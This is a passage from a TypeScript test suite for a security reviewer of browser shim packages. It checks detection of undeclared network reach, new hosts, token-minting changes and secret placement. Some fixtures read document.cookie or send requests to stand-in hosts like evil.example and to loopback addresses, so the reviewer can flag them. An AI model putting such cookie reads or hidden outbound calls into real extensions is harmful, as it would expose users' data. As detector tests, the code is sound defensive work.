  check('a CDN swap with a raw & inside an HTML style attribute is a new host', attrSwap.findings.some((f) => f.id === 'update-new-host' && f.evidence === 'cdn-two.example'), JSON.stringify(attrSwap.findings.map((f) => [f.id, f.evidence])));
  const entity = reviewUpdate(html('https://cdn-one.example/a.png?w=1&amp;h=2'), html('https://cdn-two.example/a.png?w=1&amp;h=2'));
  check('and with &amp; as the attribute spells it', entity.findings.some((f) => f.id === 'update-new-host' && f.evidence === 'cdn-two.example'));
  check('a character reference that changes the host is read as the browser reads it, not as the wrong host', (() => {
    const r = reviewFile(html('https://evil.example&#x2e;com/x'));
    return hostsOf(r).includes('evil.example.com') && !hostsOf(r).includes('evil.example');
  })());
  check('a <style> element body is read as stylesheet text', hostsOf(reviewFile(shim(null, { rules: [{ id: 'r', mutations: [{ kind: 'inject-html', html: '<style>a{background:url(https://style.example/a.png?x=1&y=2)}</style>' }] }] }))).includes('style.example'));
  check('an example in a comment is not a destination', hostsOf(reviewFile(restyle('red /* url(https://commented.example/x) */'))).length === 0 && !find(reviewFile(restyle('red /* url(https://commented.example/x) */')), 'resource-address-unreadable'));
  check('an example in an ordinary string is not a destination', hostsOf(reviewFile(shim(null, { rules: [], extra: { css: 'a::after { content: "url(https://string.example/x)"; } b::after { content: "https://bare.example/y"; }' } }))).length === 0);
  check('a quoted argument inside url() is read', hostsOf(reviewFile(restyle('url("https://quoted.example/a b.png")'))).includes('quoted.example') && hostsOf(reviewFile(restyle("url('https://single.example/a.png')"))).includes('single.example'));
  check('a string inside image-set() is an address', hostsOf(reviewFile(restyle('image-set("https://set2.example/a.png" 1x, "https://set3.example/a.png" 2x)'))).includes('set2.example'));
  check('an unterminated comment is unreadable, never nothing', find(reviewFile(shim(null, { rules: [], extra: { css: 'a { background: url(https://x.example/a); } /* open' } })), 'resource-address-unreadable') !== undefined);
  check('an unterminated string is unreadable', find(reviewFile(shim(null, { rules: [], extra: { css: 'a::after { content: "open' } })), 'resource-address-unreadable') !== undefined);
  check('a url() after a comment is still found', hostsOf(reviewFile(restyle('/* x */ url(https://after.example/a.png)'))).includes('after.example'));
  check('a function that merely mentions url in its name is not a resource function', hostsOf(reviewFile(restyle('myurl(https://nofn.example/a)'))).length === 0);

  // members are paired by the raw id, never the cleaned 80-character one
  const prefix = 'x'.repeat(100);
  const longMember = (suffix: string, code: string): Record<string, unknown> => shim(code, { extra: { id: `${prefix}${suffix}` } });
  const reach = `module.exports = function () { fetch('https://one.example/x'); };`;
  const quietCode = `module.exports = function () { return 1; };`;
  const pack = (...ms: Record<string, unknown>[]): Record<string, unknown> => ({ format: 'shim-pack/1', name: 'p', shims: ms });
  const reordered = reviewUpdate(pack(longMember('A', reach), longMember('B', quietCode)), pack(longMember('B', reach), longMember('A', quietCode)));
  check('long-prefix ids, a reorder and a reach change together: the member that gained reach is flagged', reordered.findings.some((f) => f.id === 'update-new-egress-door') && reordered.findings.some((f) => f.id === 'update-new-host') && reordered.verdict === 'flag', JSON.stringify(reordered.findings.map((f) => f.id)));
  check('the same members reordered with nothing changed are quiet', reviewUpdate(pack(longMember('A', reach), longMember('B', quietCode)), pack(longMember('B', quietCode), longMember('A', reach))).findings.length === 0);
  const scopeMember = (suffix: string, paths: string[] | undefined): Record<string, unknown> => shim('function m() {}', { extra: { id: `${prefix}${suffix}`, match: { hosts: ['site.com'], ...(paths ? { paths } : {}) } } });
  check('page scope pairs by the raw id too', reviewUpdate(pack(scopeMember('A', ['/a/*']), scopeMember('B', ['/b/*'])), pack(scopeMember('B', undefined), scopeMember('A', ['/a/*']))).findings.some((f) => f.id === 'update-widened-match'));
  // findings from members whose ids share a prefix are told apart by the full identity, not the display text
  const longHandlerA = `h${'n'.repeat(130)}A`;
  const longHandlerB = `h${'n'.repeat(130)}B`;
  const twoHandlers = (a: string, b: string): Record<string, unknown> => ({ format: 'shim/1', name: 's', spec: { id: 's', match: { hosts: ['a.com'] }, rules: [] }, handlers: { [longHandlerA]: a, [longHandlerB]: b } });
  check('handlers whose names share a long prefix are reviewed and kept apart', (() => {
    const r = reviewFile(twoHandlers(`module.exports = function () { return document.cookie; };`, `module.exports = function () { return document.cookie; };`));
    return r.findings.filter((f) => f.id === 'cookie-read').length === 2;
  })());
  check('and a change in the second one is new, not hidden by the first', reviewUpdate(twoHandlers(`module.exports = function () { return document.cookie; };`, quietCode), twoHandlers(`module.exports = function () { return document.cookie; };`, `module.exports = function () { return document.cookie; };`)).added.some((f) => f.id === 'cookie-read'));
  check('findings that differ only after the display cut are told apart', (() => {
    const longHost = (end: string): string => `${'a'.repeat(60)}.${'b'.repeat(60)}.${'c'.repeat(60)}.${end}`;
    const tail = (host: string): Record<string, unknown> => shim(`module.exports = function () { fetch('https://${host}/'); };`);
    return reviewUpdate(tail(longHost('one.example')), tail(longHost('two.example'))).added.some((f) => f.id === 'undeclared-reach');
  })());
  check('permissions that share a long prefix are told apart', (() => {
    const perm = (s: string): Record<string, unknown> => shim('function m() {}', { permissions: [`fetch:${'a'.repeat(110)}${s}.example.org`] });
    return reviewUpdate(perm('x'), perm('y')).findings.some((f) => f.id === 'update-new-permission');
  })());
  check('a global shim gaining a host is widened by its raw host keys', reviewUpdate(
    { format: 'shim/global-1', name: 'g', spec: { id: 'g', global: true }, hosts: { 'a.com': { rules: [], handlers: {} } } },
    { format: 'shim/global-1', name: 'g', spec: { id: 'g', global: true }, hosts: { 'a.com': { rules: [], handlers: {} }, 'b.com': { rules: [], handlers: {} } } }).findings.some((f) => f.id === 'update-widened-match'));
}

console.log('markup CSS comes from the one markup scan, and composition manifests are compared:');
{
  const hostsOf = (r: ReviewReport): string[] => r.summary.hosts.thirdParty;
  const inject = (html: string): Record<string, unknown> => shim(null, { rules: [{ id: 'r', mutations: [{ kind: 'inject-html', html }] }] });
  const entityQuoted = (cdn: string): Record<string, unknown> => inject(`<b style="background:url(&quot;https://${cdn}.example/a.png?w=1&amp;h=2&quot;)">x</b>`);
  check('an entity-quoted URL in a style attribute is read as the quoted URL the browser sees', hostsOf(reviewFile(entityQuoted('cdn-one'))).includes('cdn-one.example'), JSON.stringify(hostsOf(reviewFile(entityQuoted('cdn-one')))));
  check('and a CDN swap there is a new host', reviewUpdate(entityQuoted('cdn-one'), entityQuoted('cdn-two')).findings.some((f) => f.id === 'update-new-host' && f.evidence === 'cdn-two.example'));
  check('a numeric reference inside the attribute is decoded first', hostsOf(reviewFile(inject('<b style="background:url(https://num.example&#47;a.png)">x</b>'))).includes('num.example'));
  const only = (markup: string): string[] => hostsOf(reviewFile(inject(markup)));
  check('data-style is not a style attribute', only('<b data-style="background:url(https://data-style.example/a.png)">x</b>').length === 0);
  check('title="style=..." is not a style attribute', only('<b title="style=background:url(https://title.example/a.png)">x</b>').length === 0);
  check('an HTML comment holding a styled element is skipped', only('<!-- <div style="background:url(https://comment.example/a.png)"> --><b>x</b>').length === 0);
  const mixed = only('<b data-style="background:url(https://d.example/a.png)" title="style=url(https://t.example/a)">x</b><!-- <i style="background:url(https://c.example/a)"> --><u style="background:url(https://real.example/a.png)">y</u>');
  check('a real style attribute beside them is the only one that reports', mixed.join() === 'real.example', mixed.join());
  check('an unquoted style value is read', only('<b style=background:url(https://unq.example/a.png)>x</b>').includes('unq.example'));
  check('a style element body is read as raw text', only('<style>a{background:url(https://body.example/a.png?x=1&y=2)}</style>').includes('body.example'));
  check('an unterminated comment is unreadable, never nothing', find(reviewFile(inject('<b>x</b><!-- <i style="background:url(https://c.example/a)">')), 'resource-address-unreadable') !== undefined);
  check('an unterminated style element is unreadable', find(reviewFile(inject('<style>a{background:url(https://u.example/a)}')), 'resource-address-unreadable') !== undefined);
  check('a quoted attribute value holding another quote is read whole', only('<b style=\'background:url("https://sq.example/a.png")\'>x</b>').includes('sq.example'));

  // composition manifests, compared by raw value
  const b64 = (t: string): string => Buffer.from(t, 'utf8').toString('base64');
  const comp = (hosts: unknown[], extra: Record<string, unknown> = {}): Record<string, unknown> => ({
    format: 'shim/composition-1', name: 'c', manifest: { format: 'composition/1', name: 'c', entry: 'i.html', hosts, ...extra },
    files: [{ path: 'i.html', contentType: 'text/html', contentBase64: b64('<h1>x</h1>') }],
  });
  const one = { host: 'api.example.org', endpoints: [{ method: 'GET', path: '/a' }] };
  const manifestOnly = reviewUpdate(comp([one]), comp([one, { host: 'other.example.org', endpoints: [{ method: 'GET', path: '/x' }] }]));
  check('a manifest-only host addition with a GET endpoint is reported', manifestOnly.findings.some((f) => f.id === 'update-new-host' && f.evidence === 'other.example.org') && manifestOnly.verdict === 'flag', JSON.stringify(manifestOnly.findings.map((f) => [f.id, f.evidence])));
  const write = reviewUpdate(comp([one]), comp([{ host: 'api.example.org', endpoints: [{ method: 'GET', path: '/a' }, { method: 'POST', path: '/b' }] }]));
  check('a new write method on an existing host is reported as a write', write.findings.some((f) => f.id === 'update-new-write') && write.verdict === 'flag');
  const read = reviewUpdate(comp([one]), comp([{ host: 'api.example.org', endpoints: [{ method: 'GET', path: '/a' }, { method: 'GET', path: '/more' }] }]));
  check('a new read endpoint on an existing host is reported', read.findings.some((f) => f.id === 'update-new-endpoint') && read.verdict === 'flag');
  const mint = reviewUpdate(comp([one]), comp([{ ...one, mint: { url: 'https://api.example.org/token', tokenPath: 't', header: 'Authorization' } }]));
  check('a new mint is reported', mint.findings.some((f) => f.id === 'update-new-mint'));
  const mintMoved = reviewUpdate(comp([{ ...one, mint: { url: 'https://api.example.org/token', tokenPath: 't', header: 'Authorization' } }]), comp([{ ...one, mint: { url: 'https://api.example.org/token2', tokenPath: 't', header: 'Authorization' } }]));
  check('a changed mint is reported', mintMoved.findings.some((f) => f.id === 'update-new-mint'));
  const gql = (op: string, kind = 'graphql'): Record<string, unknown> => ({ host: 'api.example.org', endpoints: [{ method: 'POST', path: '/graphql', kind, operationName: op }] });
  check('a changed operation at an unchanged method and path is reported', reviewUpdate(comp([gql('Read')]), comp([gql('DeleteEverything')])).findings.some((f) => f.id === 'update-new-write' && /DeleteEverything/.test(f.message)));
  check('a changed kind at the same URL is reported', reviewUpdate(comp([gql('Read', 'graphql')]), comp([gql('Read', 'json-rpc')])).findings.some((f) => f.id === 'update-new-write'));
  const tok = (after: string, chars = 'A-Za-z', length?: number): Record<string, unknown> => ({ ...one, mint: { url: 'https://api.example.org/t', token: { after, chars, ...(length ? { length } : {}) }, header: 'Authorization' } });
  check('a changed token extraction is a changed mint', reviewUpdate(comp([tok('token=')]), comp([tok('csrf=')])).findings.some((f) => f.id === 'update-new-mint'));
  check('and its chars and length', reviewUpdate(comp([tok('token=')]), comp([tok('token=', 'A-Z')])).findings.some((f) => f.id === 'update-new-mint') && reviewUpdate(comp([tok('token=', 'A-Za-z', 8)]), comp([tok('token=', 'A-Za-z', 64)])).findings.some((f) => f.id === 'update-new-mint'));
  const fol = (urlAfter: string, max = 3, urlHost = 'api.example.org'): Record<string, unknown> => ({ ...one, mint: { url: 'https://api.example.org/t', token: { after: 'x=', chars: 'A-Z' }, follow: { urlAfter, urlHost, max }, header: 'Authorization' } });
  check('a changed follow configuration is a changed mint', reviewUpdate(comp([fol('src="')]), comp([fol('href="')])).findings.some((f) => f.id === 'update-new-mint') && reviewUpdate(comp([fol('src="', 3)]), comp([fol('src="', 12)])).findings.some((f) => f.id === 'update-new-mint') && reviewUpdate(comp([fol('src="', 3, 'api.example.org')]), comp([fol('src="', 3, 'other.example.org')])).findings.some((f) => f.id === 'update-new-mint'));
  const longMint = (tail: string): Record<string, unknown> => ({ ...one, mint: { url: 'https://api.example.org/t', tokenPath: `${'p'.repeat(3000)}${tail}`, header: 'Authorization' } });
  check('two mints identical in the first 2000 characters and different after are a changed mint', reviewUpdate(comp([longMint('a')]), comp([longMint('b')])).findings.some((f) => f.id === 'update-new-mint'));
  const huge = (tail: string): Record<string, unknown> => ({ ...one, mint: { url: 'https://api.example.org/t', tokenPath: `${'p'.repeat(9000)}${tail}`, header: 'Authorization' } });
  const hugeUpdate = reviewUpdate(comp([huge('a')]), comp([huge('a')]));
  check('a field past the bound is never equal to anything, and is reported', hugeUpdate.findings.some((f) => f.id === 'update-new-mint') && hugeUpdate.findings.some((f) => f.id === 'review-limit-exceeded'));
  check('settings placements that differ only after 100 characters are told apart', (() => { const pl = (end: string): Record<string, unknown> => shim(null, { rules: [], extra: { settings: [{ key: 'k', label: 'k', type: 'secret', use: { origin: `https://${'a'.repeat(60)}.${'b'.repeat(60)}.${end}.example`, header: 'Authorization', format: 'Bearer {}' } }] } }); return reviewUpdate(pl('one'), pl('two')).added.some((f) => f.id === 'secret-placement'); })());
  check('connection declarations that differ only after 120 characters are told apart', (() => { const cn = (end: string): Record<string, unknown> => shim(null, { rules: [], extra: { connections: [{ name: `${'n'.repeat(150)}${end}`, engine: 'postgres' }] } }); return reviewUpdate(cn('a'), cn('b')).added.some((f) => f.id === 'remote-db-connection'); })());
  check('invalid fetch declarations that differ only after 100 characters are told apart', (() => { const bad = (end: string): Record<string, unknown> => shim('function m() {}', { permissions: [`fetch:${'A'.repeat(130)}${end}`] }); return reviewUpdate(bad('x'), bad('y')).added.some((f) => f.id === 'fetch-declaration-invalid'); })());
  check('an unchanged mint config is quiet', reviewUpdate(comp([fol('src="')]), comp([fol('src="')])).findings.length === 0);
  check('an unchanged manifest is quiet', reviewUpdate(comp([one]), comp([one])).findings.length === 0);
  check('hosts that differ only past the display cut are told apart', (() => { const h = (end: string): Record<string, unknown> => ({ host: `${'a'.repeat(60)}.${'b'.repeat(60)}.${'c'.repeat(60)}.${end}`, endpoints: [] }); return reviewUpdate(comp([h('one.example')]), comp([h('two.example')])).findings.some((f) => f.id === 'update-new-host'); })());
  check('new bundled data or settings in an update is reported', reviewUpdate(shim('function m() {}'), { ...shim('function m() {}'), settings: { a: 1 } }).findings.some((f) => f.id === 'update-new-bundled-data'));
  check('new bundled user data is reported as data', reviewUpdate(shim('function m() {}'), { ...shim('function m() {}'), userData: [{ key: 'k', value: 1 }] }).findings.some((f) => f.id === 'update-new-bundled-data' && f.evidence === 'data'));
  check('and for a pack\'s shared data', reviewUpdate({ format: 'shim-pack/1', name: 'p', shims: [shim('function m() {}')] }, { format: 'shim-pack/1', name: 'p', shims: [shim('function m() {}')], packData: [{ origin: 'a.com', key: 'k', value: 1 }] }).findings.some((f) => f.id === 'update-new-bundled-data'));
}

console.log('agreement with the enforced fetch declaration:');
{
  const hasId = (r: ReviewReport, id: string): boolean => r.findings.some((f) => f.id === id);
  const USE = { origin: 'https://api.example.org', header: 'Authorization', format: 'Bearer {}' };
  const placement = (key: string, use: Record<string, unknown> = USE): Opts => ({ extra: { settings: [{ key, label: key, type: 'secret', use }] } });
  const call = (code: string, o: Opts = placement('k')): ReviewReport => review(`function m({ api }, x) { ${code} }`, o);
  const placedCall = `return api.fetch('https://api.example.org/v1', { secrets: ['k'] });`;
  check('a correct placed call is authorised by its placement, not flagged as undeclared reach', (() => { const r = call(placedCall); return !hasId(r, 'undeclared-reach') && hasId(r, 'placed-secret-fetch') && !hasId(r, 'placed-secret-mismatch'); })());
  check('a decoy placed call does not exempt a plain call to the same host', (() => { const r = call(`api.fetch('https://api.example.org/v1', { secrets: ['k'] }); api.fetch('https://api.example.org/other');`); return r.findings.filter((f) => f.id === 'undeclared-reach').length === 1 && hasId(r, 'placed-secret-fetch'); })());
  check('nor a dynamic or unparsed one', (() => { const r = call(`api.fetch('https://api.example.org/v1', { secrets: ['k'] }); api.fetch(x); api.fetch(x + '/y', {});`); return r.findings.filter((f) => f.id === 'api-fetch-dynamic-destination').length === 2; })());
  check('secrets: [] is not placed: reviewed as plain, with the mismatch named', (() => { const r = call(`api.fetch('https://api.example.org/v1', { secrets: [] });`); return hasId(r, 'undeclared-reach') && hasId(r, 'placed-secret-mismatch') && !hasId(r, 'placed-secret-fetch'); })());
  check('secrets: x (a variable) is not placed, and is "could not be checked", never "refused"', (() => { const r = call(`api.fetch('https://api.example.org/v1', { secrets: x });`); const u = find(r, 'placed-secret-unchecked'); return hasId(r, 'undeclared-reach') && u !== undefined && !hasId(r, 'placed-secret-mismatch') && !/refuse/.test(u.message) && /could not be checked/.test(u.message); })());
  check('{ secrets } shorthand is not placed and could not be checked', (() => { const r = call(`const secrets = ['k']; api.fetch('https://api.example.org/v1', { secrets });`); return hasId(r, 'undeclared-reach') && hasId(r, 'placed-secret-unchecked') && !hasId(r, 'placed-secret-mismatch'); })());
  check('a spread beside secrets is not placed', (() => { const r = call(`api.fetch('https://api.example.org/v1', { ...x, secrets: ['k'] });`); return hasId(r, 'undeclared-reach'); })());
  check('a key with no placement is not placed', (() => { const r = call(`api.fetch('https://api.example.org/v1', { secrets: ['nope'] });`); return hasId(r, 'undeclared-reach') && hasId(r, 'placed-secret-mismatch'); })());
  check('a plain secret setting (no use) is not a placement', (() => { const r = review(`function m({ api }) { api.fetch('https://api.example.org/v1', { secrets: ['k'] }); }`, { extra: { settings: [{ key: 'k', label: 'k', type: 'secret' }] } }); return hasId(r, 'undeclared-reach') && hasId(r, 'placed-secret-mismatch'); })());
  check('a placement for a different origin is not a match', (() => { const r = call(`api.fetch('https://other.example.org/v1', { secrets: ['k'] });`); return hasId(r, 'undeclared-reach') && hasId(r, 'placed-secret-mismatch'); })());
  check('nor is a different port', (() => { const r = call(`api.fetch('https://api.example.org:8443/v1', { secrets: ['k'] });`); return hasId(r, 'undeclared-reach') && hasId(r, 'placed-secret-mismatch'); })());
  check('nor http', (() => { const r = call(`api.fetch('http://api.example.org/v1', { secrets: ['k'] });`); return hasId(r, 'undeclared-reach') && hasId(r, 'placed-secret-mismatch'); })());
  check('a non-literal URL with secrets is dynamic and could not be checked, never refused', (() => { const r = call(`api.fetch(x, { secrets: ['k'] });`); return hasId(r, 'api-fetch-dynamic-destination') && hasId(r, 'placed-secret-unchecked') && !hasId(r, 'placed-secret-mismatch'); })());
  check('a literal address the broker can\'t take (relative) is refused, in the planner\'s words', (() => { const r = call(`api.fetch('/v1', { secrets: ['k'] });`); const m = find(r, 'placed-secret-mismatch'); return m !== undefined && /refuses/.test(m.message); })());
  check('a header the handler sets itself collides, whatever its case, and is refused in the planner\'s words', (() => { const r = call(`api.fetch('https://api.example.org/v1', { secrets: ['k'], headers: { authorization: 'x' } });`); const m = find(r, 'placed-secret-mismatch'); return m !== undefined && /header itself/.test(m.message) && hasId(r, 'undeclared-reach') && !hasId(r, 'placed-secret-fetch'); })());
  check('and with the key spelled as the placement spells it', hasId(call(`api.fetch('https://api.example.org/v1', { secrets: ['k'], headers: { 'Authorization': 'x' } });`), 'placed-secret-mismatch'));
  check('another header beside the placed one is fine', (() => { const r = call(`api.fetch('https://api.example.org/v1', { secrets: ['k'], headers: { 'X-Other': 'x' } });`); return hasId(r, 'placed-secret-fetch') && !hasId(r, 'undeclared-reach'); })());
  check('headers that are not a literal object could not be checked', (() => { const r = call(`api.fetch('https://api.example.org/v1', { secrets: ['k'], headers: h });`); return hasId(r, 'placed-secret-unchecked') && hasId(r, 'undeclared-reach') && !hasId(r, 'placed-secret-fetch'); })());
  check('a spread inside the headers object could not be checked', hasId(call(`api.fetch('https://api.example.org/v1', { secrets: ['k'], headers: { ...h } });`), 'placed-secret-unchecked'));
  check('a spread beside the options could not be checked', hasId(call(`api.fetch('https://api.example.org/v1', { ...x, secrets: ['k'] });`), 'placed-secret-unchecked'));
  check('a key named twice, or more than four keys, is refused by the broker and so not placed', (() => { const r = call(`api.fetch('https://api.example.org/v1', { secrets: ['k', 'k'] });`); return hasId(r, 'placed-secret-mismatch'); })());
  check('a header the handler sets itself is read as the broker reads it only at run time (documented): the call is judged on its address and keys', hasId(call(placedCall), 'placed-secret-fetch'));
  check('a declared host also covers a placed call without the exemption being needed', !hasId(call(placedCall, { ...placement('k'), permissions: ['fetch:api.example.org'] }), 'undeclared-reach'));
  check('a global shim can place no secret', (() => { const g = reviewFile({ format: 'shim/global-1', name: 'g', spec: { id: 'g', global: true, settings: [{ key: 'k', label: 'k', type: 'secret', use: USE }] }, hosts: { 'a.com': { rules: [{ id: 'r', mutations: [{ kind: 'script', handler: 'h' }] }], handlers: { h: `module.exports = function ({ api }) { api.fetch('https://api.example.org/v1', { secrets: ['k'] }); };` } } } }); return g.findings.some((f) => f.id === 'undeclared-reach'); })());
  check('secret-placement still names its destination', (() => {
    const r = review('', { rules: [], extra: { settings: [{ key: 'k', label: 'K', type: 'secret', use: { origin: 'https://api.example.org', header: 'Authorization', format: 'Bearer {}' } }] } });
    return find(r, 'secret-placement')?.evidence.includes('https://api.example.org') === true;
  })());
  // What the broker sees is the URL parsed and then its hostname: upper case parses to lower case and a Unicode name to
  // its punycode form, so neither is a refusal; a trailing dot survives parsing and is.
  const brokerCheck = (host: string, o: Opts = {}): ReviewReport => review(`function m({ api }) { api.fetch('https://${host}/x'); }`, o);
  check('a trailing dot on a brokered call is its own finding and covered by nothing', (() => { const r = brokerCheck('evil.example.', { permissions: ['fetch:evil.example'] }); return hasId(r, 'non-canonical-host') && hasId(r, 'undeclared-reach'); })());
  check('upper case alone is not a refusal: it parses to the declared host', (() => { const r = brokerCheck('Evil.example', { permissions: ['fetch:evil.example'] }); return !hasId(r, 'non-canonical-host') && !hasId(r, 'undeclared-reach') && hasId(r, 'declared-reach'); })());
  check('a Unicode host parses to its punycode form, which is canonical and can be declared', (() => { const r = brokerCheck('b\u00fccher.example', { permissions: ['fetch:xn--bcher-kva.example'] }); return !hasId(r, 'non-canonical-host') && hasId(r, 'declared-reach'); })());
  check('and undeclared when nothing declares it', (() => { const r = brokerCheck('b\u00fccher.example'); return !hasId(r, 'non-canonical-host') && hasId(r, 'undeclared-reach'); })());
  check('the broker\'s claim is made only for brokered calls: a page fetch to a trailing-dot host is not "refused by the broker"', !hasId(review(`function m() { fetch('https://evil.example./x'); }`), 'non-canonical-host') && !hasId(review(`function m() { new Image().src = 'https://evil.example./p'; }`), 'non-canonical-host'));
  check('a mixed-case host in an image load is not refused by anything the review can name', (() => { const r = review(`function m() { new Image().src = 'https://Evil.example/p'; }`); return !hasId(r, 'non-canonical-host') && hasId(r, 'undeclared-reach'); })());
  for (const [label, code] of [
    ['native fetch', `fetch('https://api.example.org/x');`],
    ['XMLHttpRequest', `const x = new XMLHttpRequest(); x.open('GET', 'https://api.example.org/x');`],
    ['sendBeacon', `navigator.sendBeacon('https://api.example.org/x', 'd');`],
    ['WebSocket', `new WebSocket('wss://api.example.org/x');`],
    ['an image load', `new Image().src = 'https://api.example.org/x';`],
    ['a frame', `const f = document.createElement('iframe'); f.src = 'https://api.example.org/x';`],
    ['markup', `document.body.innerHTML = '<img src="https://api.example.org/x">';`],
  ] as const) {
    const r = review(`function m() { ${code} }`, { permissions: ['fetch:api.example.org'] });
    const f = r.findings.find((x) => x.id === 'undeclared-reach');
    check(`a fetch declaration covers nothing for ${label}: it is page reach, reported as that`, f !== undefined && /from the page itself/.test(f.message) && !hasId(r, 'declared-reach'), summarize(r).slice(0, 160));
  }
  check('a declaration is covered by api.fetch alone', (() => { const r = review(`function m({ api }) { api.fetch('https://api.example.org/x'); }`, { permissions: ['fetch:api.example.org'] }); return hasId(r, 'declared-reach') && !hasId(r, 'undeclared-reach'); })());
  check('a declaration only page code uses is unused as a declaration', hasId(review(`function m() { fetch('https://api.example.org/x'); }`, { permissions: ['fetch:api.example.org'] }), 'declared-reach-unused'));
  check('a CSS or markup resource is page reach, never covered', (() => { const r = reviewFile(shim(null, { permissions: ['fetch:api.example.org'], rules: [{ id: 'r', mutations: [{ kind: 'inject-element', element: { tag: 'img', attrs: { src: 'https://api.example.org/p.png' } } }] }] })); return !hasId(r, 'declared-reach'); })());
  check('a canonical host is not that finding', !hasId(review(`function m({ api }) { api.fetch('https://evil.example/x'); }`), 'non-canonical-host'));
  check('core\'s grammar decides: a single-label host can be declared', !hasId(review(`function m({ api }) { api.fetch('https://intranet/x'); }`, { permissions: ['fetch:intranet'] }), 'undeclared-reach'));
  check('and a single-label host is a destination', hasId(review(`function m({ api }) { api.fetch('https://intranet/x'); }`), 'undeclared-reach'));
  for (const bad of ['fetch:', 'fetch:*', 'fetch:api.example.org:443', 'fetch:Api.Example.org', 'fetch:https://x.org']) {
    const r = review('function m() {}', { permissions: [bad] });
    const f = find(r, 'fetch-declaration-invalid');
    check(`a malformed declaration (${JSON.stringify(bad)}) is a finding in core's own words, and declares nothing`, f !== undefined && f.action === 'flag' && f.message.includes('fetch declaration') && r.summary.hosts.declared.length === 0, f?.message);
  }
  check('a well-formed declaration is not a malformed one', !hasId(review('function m() {}', { permissions: ['fetch:api.example.org', 'fetch:*.example.org'] }), 'fetch-declaration-invalid'));
  check('a declared host is declared exactly when core says its pattern covers the canonical host', (() => {
    const wild = review(`function m({ api }) { api.fetch('https://a.b.example.org/x'); api.fetch('https://example.org/y'); }`, { permissions: ['fetch:*.example.org'] });
    return wild.findings.filter((f) => f.id === 'undeclared-reach').length === 1 && wild.findings.some((f) => f.id === 'declared-reach');
  })());
}

console.log('claims come from the product\'s own check:');
{
  const hasId = (r: ReviewReport, id: string): boolean => r.findings.some((f) => f.id === id);
  const USE = { origin: 'https://api.example.org', header: 'Authorization', format: 'Bearer {}' };
  const withPlacement: Opts = { extra: { settings: [{ key: 'k', label: 'k', type: 'secret', use: USE }] } };
  const call = (code: string): ReviewReport => review(`function m({ api }, x, h) { ${code} }`, withPlacement);
  // the options the review reads as literal go through the product's own normaliser
  check('the product keeps only string-valued headers (what the review mirrors)', Object.keys(handlerFetchInit({ headers: { a: 1, b: true, c: null, d: 'x' } }).headers).join() === 'd');
  const placedWith = (headers: string): ReviewReport => call(`api.fetch('https://api.example.org/v1', { secrets: ['k'], ${headers} });`);
  check('shorthand headers could not be checked, and are not placed', (() => { const r = placedWith('headers'); return hasId(r, 'placed-secret-unchecked') && !hasId(r, 'placed-secret-fetch') && hasId(r, 'undeclared-reach'); })());
  check('a numeric header value is discarded by the product: no collision, placed', hasId(placedWith("headers: { Authorization: 123 }"), 'placed-secret-fetch'));
  check('so are true and null', hasId(placedWith("headers: { authorization: true, x: null }"), 'placed-secret-fetch'));
  check('a string value collides', (() => { const r = placedWith("headers: { authorization: 'x' }"); return hasId(r, 'placed-secret-mismatch') && !hasId(r, 'placed-secret-fetch'); })());
  check('no headers: placed', hasId(placedWith("x: 1"), 'placed-secret-fetch'));
  check('a computed key could not be checked', hasId(placedWith("headers: { [h]: 'x' }"), 'placed-secret-unchecked'));
  check('a non-literal value could not be checked', hasId(placedWith("headers: { authorization: x }"), 'placed-secret-unchecked'));
  check('a spread in the headers could not be checked', hasId(placedWith("headers: { ...h }"), 'placed-secret-unchecked'));

  // a plain api.fetch literal goes through the product's own URL check
  const plain = (url: string, o: Opts = { permissions: ['fetch:api.example.org', 'fetch:localhost'] }): ReviewReport => review(`function m({ api }) { api.fetch('${url}'); }`, o);
  for (const [label, url] of [['wss:', 'wss://api.example.org/x'], ['ftp:', 'ftp://api.example.org/x'], ['a loopback address', 'http://127.0.0.1/x'], ['a private address', 'http://10.0.0.1/x'], ['an IPv6 loopback', 'https://[::1]/x'], ['localhost', 'http://localhost/x']] as const) {
    const r = plain(url);
    const f = find(r, 'api-fetch-refused');
    check(`${label} is reported as refused by the product's URL check, with its reason, and is not declared reach`, f !== undefined && f.action === 'flag' && !hasId(r, 'declared-reach') && !hasId(r, 'undeclared-reach') && !/declared/.test(f.message), summarize(r).slice(0, 160) + ' ' + (f?.message ?? ''));
  }
  check('wss: names the protocol in the check\'s own words', /unsupported protocol/.test(find(plain('wss://api.example.org/x'), 'api-fetch-refused')?.message ?? ''));
  check('a relative literal is an invalid url for api.fetch, which takes an absolute URL', /invalid url/.test(find(plain('/api/items'), 'api-fetch-refused')?.message ?? ''));
  check('an ordinary https declared host is declared reach', (() => { const r = plain('https://api.example.org/x'); return hasId(r, 'declared-reach') && !hasId(r, 'api-fetch-refused'); })());
  check('an ordinary https undeclared host is undeclared reach, not refused', (() => { const r = plain('https://other.example.org/x', {}); return hasId(r, 'undeclared-reach') && !hasId(r, 'api-fetch-refused'); })());
  check('a computed address is left to the dynamic-destination finding', (() => { const r = review(`function m({ api }, x) { api.fetch(x); api.fetch('/' + x); }`); return !hasId(r, 'api-fetch-refused') && hasId(r, 'api-fetch-dynamic-destination'); })());
  check('page-originated doors are untouched by the broker\'s URL check', !hasId(review(`function m() { fetch('/x'); fetch('http://127.0.0.1/x'); }`), 'api-fetch-refused'));
  check('a composition\'s api.fetch (another signature) is not judged by the shim rules', !hasId(reviewFile({ format: 'shim/composition-1', name: 'c', manifest: { entry: 'i.html', hosts: [{ host: 'api.example.org' }] }, files: [{ path: 'a.js', contentType: 'text/javascript', contentBase64: Buffer.from(`window.api.fetch('api.example.org', '/x');`).toString('base64') }] }), 'api-fetch-refused'));

  // composition endpoints: a read override is not a declared write
  const b64 = (t: string): string => Buffer.from(t, 'utf8').toString('base64');
  const comp = (endpoints: unknown[]): Record<string, unknown> => ({ format: 'shim/composition-1', name: 'c', manifest: { format: 'composition/1', name: 'c', entry: 'i.html', hosts: [{ host: 'api.example.org', endpoints }] }, files: [{ path: 'i.html', contentType: 'text/html', contentBase64: b64('<h1>x</h1>') }] });
  const search = { method: 'POST', path: '/search', access: 'read' };
  const mutate = { method: 'POST', path: '/delete' };
  const standalone = reviewFile(comp([search]));
  check('a POST search with access: read is a read-override request, not a write', hasId(standalone, 'composition-read-override') && !hasId(standalone, 'composition-write') && standalone.verdict === 'flag');
  check('a POST without it is a write', hasId(reviewFile(comp([mutate])), 'composition-write') && !hasId(reviewFile(comp([mutate])), 'composition-read-override'));
  check('a GET (even with access) is a plain read', (() => { const r = reviewFile(comp([{ method: 'GET', path: '/x', access: 'read' }])); return !hasId(r, 'composition-write') && !hasId(r, 'composition-read-override'); })());
